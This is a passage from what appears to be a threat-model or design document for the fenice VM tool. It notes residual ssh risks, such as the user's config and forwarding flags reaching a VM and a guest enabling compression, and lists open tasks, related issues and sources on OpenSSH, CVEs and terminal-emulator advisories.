  - Plain `ssh` reads the user's whole config and command line: `-A -o IdentityAgent=...`, `-X`, `-Y`, and a `Host *` `IdentityFile` or `SendEnv` still reach a VM. `fenice doctor` reports the config part only.
  - The guest can turn on compression and so reach the client's inflate code; only a current ssh helps.
- Fix the open points of section 9 (the key wording, the code-server certificate in milestone 5).
- Coordinate with #182 (M11), #297 (M03) and #456 (M10), which also edit `THREAT_MODEL.md` section 2.

## Sources

- OpenSSH release notes: https://www.openssh.org/releasenotes.html, https://www.openssh.org/txt/release-7.1p2, https://www.openssh.org/txt/release-8.0, https://www.openssh.org/txt/release-8.3, https://www.openssh.org/txt/release-8.4, https://www.openssh.org/txt/release-9.0, https://www.openssh.org/txt/release-9.2, https://www.openssh.org/txt/release-9.5, https://www.openssh.org/txt/release-10.0, https://www.openssh.org/txt/release-10.1, https://www.openssh.org/txt/release-10.3, https://www.openssh.org/txt/release-10.4, https://www.openssh.org/txt/release-10.5, https://www.openssh.org/txt/release-10.6 (the same files are at www.openssh.com, which redirects)
- ssh_config(5): https://man.openbsd.org/ssh_config.5
- OpenSSH source at `V_10_6_P2`: https://github.com/openssh/openssh-portable/tree/V_10_6_P2 (`clientloop.c`, `ssh.c`, `sshconnect.c`, `sshconnect2.c`, `readconf.c`, `channels.c`, `cipher.c`, `kex.c`, `utf8.c`)
- Apple's OpenSSH source: https://github.com/apple-oss-distributions/OpenSSH (`openssh/sshconnect.c`, `NoHostAuthenticationForProxyCommand`)
- CVE records: https://cveawg.mitre.org/api/cve/CVE-2016-0777 (and the same path for each CVE named above)
- Qualys: https://www.qualys.com/2016/01/14/cve-2016-0777-cve-2016-0778/openssh-cve-2016-0777-cve-2016-0778.txt, https://www.qualys.com/2023/07/19/cve-2023-38408/rce-openssh-forwarded-ssh-agent.txt, https://www.qualys.com/2025/02/18/openssh-mitm-dos.txt
- scp advisory: https://sintonen.fi/advisories/scp-client-multiple-vulnerabilities.txt
- Terrapin: https://terrapin-attack.com/
- Apple, macOS 27.3: https://support.apple.com/en-us/150143
- Apple Terminal guide: https://support.apple.com/guide/terminal/change-profiles-advanced-settings-trmladvn/mac
- rsync: https://kb.cert.org/vuls/id/952657, https://github.com/RsyncProject/rsync/blob/master/NEWS.md, https://github.com/RsyncProject/rsync/blob/master/compat.c
- Ghostty: https://ghostty.org/docs/config/reference, https://github.com/ghostty-org/ghostty/blob/main/src/config/Config.zig, advisories https://github.com/ghostty-org/ghostty/security/advisories/GHSA-cw69-wm67-5pv8, https://github.com/ghostty-org/ghostty/security/advisories/GHSA-mfw9-xcr3-7gfp, https://github.com/ghostty-org/ghostty/security/advisories/GHSA-2r63-vmw6-3m3c, https://github.com/ghostty-org/ghostty/security/advisories/GHSA-5hcq-3j4q-4v6p, https://github.com/ghostty-org/ghostty/security/advisories/GHSA-hp9c-qp4q-cpw3, https://github.com/ghostty-org/ghostty/security/advisories/GHSA-mhff-mv4q-fp63, https://github.com/ghostty-org/ghostty/security/advisories/GHSA-4hwh-wx3w-3fqg, https://github.com/ghostty-org/ghostty/security/advisories/GHSA-v8cw-fg4j-jcc4, https://github.com/ghostty-org/ghostty/security/advisories/GHSA-w9q4-5jvv-mcv4, https://github.com/ghostty-org/ghostty/security/advisories/GHSA-qjfx-r533-6vx3
- iTerm2: https://iterm2.com/documentation-preferences-general.html, https://iterm2.com/documentation-escape-codes.html, https://iterm2.com/documentation-one-page.html, https://iterm2.com/news.html, changelogs https://iterm2.com/downloads/stable/iTerm2-3_6_10.changelog, https://iterm2.com/downloads/stable/iTerm2-3_7_9.changelog, https://iterm2.com/downloads/stable/iTerm2-3_7_10.changelog, source https://github.com/gnachman/iTerm2/blob/master/sources/iTermAdvancedSettingsModel.m
- Rex: https://www.superlogical.com/rex/docs/reference/mac-settings, https://www.superlogical.com/rex/changelog
- tmux source: https://github.com/tmux/tmux/blob/master/input.c, https://github.com/tmux/tmux/blob/master/options-table.c
- Terminal escape survey: https://dgl.cx/2023/09/ansi-terminal-security, test tool https://github.com/dgl/vt-houdini
- Cookies: https://www.rfc-editor.org/rfc/rfc6265#section-8.5, Chromium https://github.com/chromium/chromium/blob/main/net/cookies/cookie_util.cc
- Chrome Local Network Access: https://developer.chrome.com/docs/modern-web-guidance/guides/security/local-network-access, https://developer.chrome.com/blog/local-network-access
- Public Suffix List: https://publicsuffix.org/list/public_suffix_list.dat, https://github.com/publicsuffix/list/wiki/Format
- fenice issues: #183, #297, #298, #300, #345, #399, #456, #458, #469, #470, #471, #472, #473, #474 in https://github.com/plumarius/fenice/issues
